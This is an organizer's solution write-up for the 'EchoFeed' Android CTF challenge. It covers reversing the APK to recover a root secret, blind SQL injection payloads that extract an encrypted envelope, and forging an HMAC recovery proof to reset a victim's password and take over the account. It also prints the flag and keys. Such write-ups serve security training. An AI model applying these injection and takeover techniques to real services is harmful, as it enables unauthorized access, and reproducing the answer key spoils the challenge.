# EchoFeed - Organizer Solution

**Flag:** `Alphactf{good_job_Android_go_brrrrr}`

## The chain

EchoFeed is a three-stage Android reversing and account-takeover challenge.

1. **Reverse the client.** JADX exposes the dormant `com.echofeed.legacy.migration`
   package, the retired directory route, the record DTO, the recovery contract
   and the JNI bridge. Ghidra can recover the embedded 32-byte root secret, the
   HKDF parameters, the AES-GCM envelope format and the recovery-proof HMAC.
2. **Extract and decrypt Alice's envelope.** The legacy directory filter is the
   one intentional SQL injection. The normal response omits `envelope_b64`;
   a boolean oracle recovers it from `legacy_migration_records`. Decrypting the
   `EMB1` envelope with the native root secret yields Alice's UUID and her
   32-byte recovery seed.
3. **Recover Alice and read the DM.** The recovery completion endpoint validates
   the HMAC proof but never checks the pending transaction. A fabricated UUID
   request ID is accepted. Set a new Alice password, log in as `alice_dev`, and
   read the flag message in the conversation with `marcus_sec`.

## Static clues

JADX search terms:

```text
legacy
migration
archive
directory
deriveEnvelopeKey
makeRecoveryProof
```

The retired package contains:

- `LegacyMigrationApi` with `GET /api/legacy/v1/migration/directory?filter=...`
- `LegacyMigrationRecordDto` with `account_uuid`, `display_name`, `envelope_b64`
- `LegacyMigrationContract` with the table/column/format hints
- `LegacyMigrationBridge` with the two native functions
- `LegacyMigrationRepository` showing the dormant call graph
- `AccountRecoveryApi` and the recovery DTOs

The native library keeps these analysis strings:

```text
EchoFeed/legacy-migration/v1
recovery-envelope
echofeed:legacy-envelope:v1
echofeed-recovery-v1
EMB1
```

The embedded root secret is `c34bb39061b67939fcd7f45e41f5f74181c1dbda62f59c9787911ecbcd294a34`.
HKDF-SHA256 uses salt `EchoFeed/legacy-migration/v1` and info
`recovery-envelope` to produce the 32-byte AES key.

## Stage 2 - SQL injection and envelope decryption

The legacy directory requires the competition team token but no EchoFeed user
session. The normal query:

```text
GET /api/legacy/v1/migration/directory?filter=alice_dev
```

returns Alice's UUID and display name, but not `envelope_b64`. The filter is
concatenated into:

```sql
SELECT account_uuid::text, display_name
FROM legacy_migration_records
WHERE display_name ILIKE '%<filter>%'
ORDER BY display_name LIMIT 5;
```

A true payload:

```text
alice_dev' AND '1'='1' -- 
```

returns Alice's row; a false payload returns `{"items":[]}`. A character oracle:

```text
alice_dev' AND (SELECT ascii(substring(envelope_b64,1,1))
FROM legacy_migration_records WHERE display_name='alice_dev') > 82 -- 
```

`solution/solve.py` automates the binary extraction of all 119 base64url
characters, decrypts the envelope and parses:

```text
version(1) || account_uuid(16) || recovery_seed(32) || issued_at(8, big-endian)
```

## Stage 3 - Recovery proof and account takeover

Proof payload, UTF-8 with no trailing newline:

```text
echofeed-recovery-v1
{alice_uuid_lowercase}
{YYYY-MM-DD_UTC}
```

`proof = BASE64URL_NOPAD(HMAC-SHA256(recovery_seed, payload))`.

Submit:

```json
{
  "request_id": "a-new-random-valid-uuid",
  "account_uuid": "alice-uuid",
  "proof": "calculated-proof",
  "new_password": "RecoveredAlice123!"
}
```

The handler validates the proof and updates Alice's password, but does not look
up the request ID, its owner, expiry or consumption. The fabricated UUID is
accepted. Log in as `alice_dev`, open the conversation with `marcus_sec`, and
read the flag.

## Local test

From the challenge directory:

```bash
cd solution
cp local.env.example local.env
docker compose --env-file local.env up --build -d

python3 -m venv .venv
.venv/bin/pip install requests cryptography
set -a; . local.env; set +a
.venv/bin/python solve.py \
  --base-url http://127.0.0.1:18080 \
  --team-token dev-token-team-01 \
  --root-secret "$LEGACY_ROOT_SECRET" \
  --expected-flag "$FLAG"
```

Expected tail:

```text
[+] candidate ...
[+] decrypted account UUID: <alice-uuid>
[+] recovery seed: <hex>
[+] recovery response: {'status': 'recovery_completed'}
[+] flag: Alphactf{good_job_Android_go_brrrrr}
[*] full chain succeeded
```

The local backend accepts `dev-token-team-01` through `dev-token-team-16`.
Production uses `PLATFORM_MODE=rctf2`: the app sends the player's rCTF team
token in `X-RCTF-Token`, and the backend verifies it through
`/api/v2/auth/verify` and `/api/v2/users/me`.

## APK test

The release APK defaults to
`https://reverse-echofeed.challs.alphabit.club:9092`. For local testing, edit
the API base URL field to `http://10.0.2.2:18080` on an emulator, paste
`dev-token-team-01` as the team token, and register or log in.

## Notes

- The static flag is shared across team instances by organizer request. Each
  team still receives a separate database, Alice UUID, recovery seed, nonce
  and migration envelope.
- A solver can implement the crypto outside Android after recovering the root
  secret; JADX/Ghidra are sufficient and Frida is not required.
